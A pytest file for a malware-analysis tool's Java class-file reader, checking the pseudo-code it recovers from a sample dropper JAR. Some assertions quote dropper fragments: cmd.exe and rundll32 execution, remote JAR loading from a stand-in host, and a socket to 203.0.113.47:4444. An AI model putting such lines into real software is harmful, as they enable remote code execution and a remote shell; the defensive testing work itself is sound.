"""Own Java class-file reader (parsers/class_disasm.py), next to the decompiler (Kuna), and its use by the Java engine."""

from __future__ import annotations

import random
import zipfile
from pathlib import Path

import pytest

from docutracex.parsers import class_disasm as cd
from docutracex.parsers import java

ROOT = Path(__file__).resolve().parent.parent
JAR = ROOT / "samples" / "java" / "sample_java_dropper.jar"


def _classes() -> dict[str, bytes]:
    with zipfile.ZipFile(JAR) as z:
        return {Path(n).name: z.read(n) for n in z.namelist() if n.endswith(".class")}


def test_pseudo_code_of_the_dropper() -> None:
    res = cd.analyze(_classes()["Visor.class"])
    assert res["ok"] and res["java"] == "11" and res["class"] == "com.facturas.visor.Visor"
    assert res["super"] == "java.lang.ClassLoader" and "java.net.URLClassLoader" in res["imports"]
    code = res["code"]
    assert 'Runtime.getRuntime().exec(new String[]{"cmd.exe", "/c", "start", "", v2.toString()})' in code
    assert 'new URLClassLoader(new URL[]{new URL("http://cdn-update.example.net/files/factura_2026-0187.jar")})' in code
    assert '"Start-Process " + String.valueOf(v2)' in code            # invokedynamic concatenation
    assert 'v6.invoke(v5.getMethod("getRuntime"' in code               # reflection chain kept
    assert 'new Socket("203.0.113.47", 4444)' in code                  # inside the lambda's body
    assert "lambda[run]() -> Visor.lambda$main$0" in code
    kinds = {b["kind"] for b in res["behaviours"]}
    assert {"exec", "class_loading", "reflection", "network", "base64", "file_write"} <= kinds
    calls = {c["call"] for c in res["calls"]}
    assert {"java.lang.Runtime.exec", "com.facturas.visor.Visor.defineClass", "java.lang.Class.forName"} <= calls
    assert "rundll32.exe C:\\Users\\Public\\fac.dll,DllRegisterServer" in res["strings"]


def test_stringbuilder_chain_folds_into_one_url() -> None:
    res = cd.analyze(_classes()["Cfg.class"])
    assert res["java"] == "8"
    assert 'return "https://billing-portal.example/f/2026-0187.pdf";' in res["code"]
    assert "https://billing-portal.example/f/2026-0187.pdf" in res["strings"]


def test_descriptors_and_names() -> None:
    assert cd.method_types("(Ljava/lang/String;[BIJ)V") == (["String", "byte[]", "int", "long"], "void")
    assert cd.method_types("([[Ljava/util/Map$Entry;)Ljava/lang/Object;") == (["Map.Entry[][]"], "Object")
    assert cd.java_version(52) == "8" and cd.java_version(45) == "1.1"
    assert cd.jstr('a"b\\c\n\x01') == '"a\\"b\\\\c\\n\\u0001"'


def test_hostile_and_truncated_classes_never_raise() -> None:
    blob = _classes()["Visor.class"]
    rnd = random.Random(187)
    for cut in (0, 4, 9, 10, 40, len(blob) // 2, len(blob) - 1):
        cd.analyze(blob[:cut])
    for _ in range(300):
        b = bytearray(blob)
        for _k in range(rnd.randint(1, 12)):
            b[rnd.randrange(8, len(b))] = rnd.randrange(256)
        res = cd.analyze(bytes(b))
        assert isinstance(res, dict)
    assert cd.analyze(b"not a class")["ok"] is False


def test_compare_with_decompiled_source() -> None:
    res = cd.analyze(_classes()["Visor.class"])
    src = ('Runtime.getRuntime().exec(new String[]{"cmd.exe", "/c"});\n'
           'Object o = new Hidden("only-in-the-source.example");\n')
    c = cd.compare(src, res)
    assert "call exec" in c["both"] and "string cmd.exe" in c["both"]
    assert {"new Hidden", "string only-in-the-source.example"} <= set(c["only_kuna"])
    assert "call defineClass" in c["only_docutracex"]


def test_java_engine_uses_the_own_reader_without_kuna(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setattr(java, "_decompile", lambda _p: "")
    p = tmp_path / "Visor.class"
    p.write_bytes(_classes()["Visor.class"])
    findings, script = java.scan_class(p, p.read_bytes(), "Visor.class")
    assert script["source"] == "own class reader" and "Runtime.getRuntime().exec" in script["code"]
    assert "kuna_compare" not in script
    rules = {f["rule"] for f in findings}
    assert {"java_resolved_exec", "java_exec", "java_defineclass", "java_download"} <= rules
    ev = next(f for f in findings if f["rule"] == "java_resolved_exec")["evidence"]
    assert "cmd.exe" in ev and "powershell" in ev


def test_java_engine_compares_with_kuna(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setattr(java, "_decompile", lambda _p: 'class Visor { void m() { Runtime.getRuntime().exec("x"); } }')
    p = tmp_path / "Visor.class"
    p.write_bytes(_classes()["Visor.class"])
    _f, script = java.scan_class(p, p.read_bytes(), "Visor.class")
    assert script["source"] == "decompiled" and "own_code" in script
    assert script["kuna_compare"]["only_kuna"] == ["string x"] and "only in Kuna" in script["note"]


def test_real_kuna_finds_nothing_the_own_reader_misses(tmp_path: Path) -> None:
    from docutracex.codeanalysis import kuna
    if not kuna.executable():
        pytest.skip("Kuna not provisioned")
    for name, blob in _classes().items():
        p = tmp_path / name
        p.write_bytes(blob)
        src = java._decompile(p)
        if src:
            c = cd.compare(src, cd.analyze(blob))
            assert not c["only_kuna"], (name, c["only_kuna"])


def test_kuna_source_is_only_taken_when_it_is_java(tmp_path: Path, monkeypatch) -> None:
    import subprocess

    from docutracex.codeanalysis import kuna
    said = {"rc": 0, "out": "// Class: X\npublic class X {\n}\n"}
    asked = []
    monkeypatch.setattr(kuna, "_run", lambda args, t: asked.append(args) or subprocess.CompletedProcess(args, said["rc"], said["out"], ""))
    p = tmp_path / "X.class"
    assert kuna.java_source(p).startswith("// Class: X") and asked == [["decompile-all", str(p)]]
    assert kuna._valid(["decompile-all"])                              # what an isolated analysis asks for outside
    for bad in ({"rc": 1}, {"rc": 0, "out": "error: not a JVM file"}, {"rc": 0, "out": ""}):
        said.update(bad)
        assert kuna.java_source(p) == ""
    monkeypatch.setattr(kuna, "_run", lambda args, t: None)
    assert kuna.java_source(p) == ""
